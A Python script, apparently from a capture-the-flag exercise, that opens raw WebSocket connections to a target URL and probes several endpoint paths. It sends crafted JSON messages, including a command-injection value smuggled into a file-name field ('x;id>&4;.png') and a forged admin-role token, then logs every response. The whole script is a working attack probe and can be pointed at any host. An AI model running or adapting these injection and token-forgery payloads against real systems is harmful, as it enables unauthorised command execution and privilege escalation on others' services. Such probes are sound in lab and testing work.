#!/usr/bin/env python3
import argparse
import base64
import hashlib
import json
import os
import socket
import struct
import time
import urllib.parse


def ws_frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    first = b"\x81"
    if len(data) < 126:
        hdr = first + bytes([0x80 | len(data)])
    elif len(data) < 65536:
        hdr = first + bytes([0x80 | 126]) + struct.pack("!H", len(data))
    else:
        hdr = first + bytes([0x80 | 127]) + struct.pack("!Q", len(data))
    masked = bytes(b ^ key[i % 4] for i, b in enumerate(data))
    return hdr + key + masked


def recv_frame(sock):
    sock.settimeout(2)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        length = b2 & 0x7f
        if length == 126:
            length = struct.unpack("!H", sock.recv(2))[0]
        elif length == 127:
            length = struct.unpack("!Q", sock.recv(8))[0]
        masked = b2 & 0x80
        mask = sock.recv(4) if masked else b""
        data = b""
        while len(data) < length:
            chunk = sock.recv(length - len(data))
            if not chunk:
                break
            data += chunk
        if masked:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"fin_opcode": b1, "payload": data.decode("utf-8", "replace"), "raw_len": len(data)}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def handshake(base, path):
    u = urllib.parse.urlparse(base)
    host = u.hostname
    port = u.port or (443 if u.scheme == "https" else 80)
    sock = socket.create_connection((host, port), timeout=5)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "Origin: http://localhost\r\n"
        "User-Agent: codex-ctf-ws-probe/1.0\r\n"
        "\r\n"
    )
    sock.sendall(req.encode())
    resp = b""
    sock.settimeout(5)
    while b"\r\n\r\n" not in resp and len(resp) < 8192:
        resp += sock.recv(1024)
    text = resp.decode("iso-8859-1", "replace")
    ok = " 101 " in text.split("\r\n", 1)[0]
    return sock, text, ok


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_ws_probe.json")
    args = ap.parse_args()
    paths = ["/", "/ws", "/socket", "/realtime", "/ws/", "/realtime/"]
    messages = [
        {"type": "process", "name": "x;id>&4;.png"},
        {"type": "message", "message": "hello"},
        {"type": "auth", "token": ""},
        {"type": "auth", "token": "v1|username=whale|role=admin|exp=9999999999.00"},
        {"type": "admin", "name": "x;id>&4;.png"},
    ]
    transcript = []
    for path in paths:
        rec = {"path": path}
        try:
            sock, hs, ok = handshake(args.base, path)
            rec["handshake"] = hs
            rec["upgraded"] = ok
            rec["frames"] = []
            if ok:
                first = recv_frame(sock)
                rec["frames"].append({"direction": "recv-initial", "frame": first})
                for msg in messages:
                    wire = json.dumps(msg, separators=(",", ":"))
                    sock.sendall(ws_frame(wire))
                    time.sleep(0.1)
                    rec["frames"].append({"direction": "send", "payload": wire})
                    rec["frames"].append({"direction": "recv", "frame": recv_frame(sock)})
            sock.close()
        except Exception as e:
            rec["error"] = type(e).__name__
            rec["message"] = str(e)
        transcript.append(rec)
        print(path, "upgraded", rec.get("upgraded"), "status", (rec.get("handshake") or rec.get("message", "")).splitlines()[:1])
        for fr in rec.get("frames", [])[:12]:
            print(" ", fr)
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "transcript": transcript}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
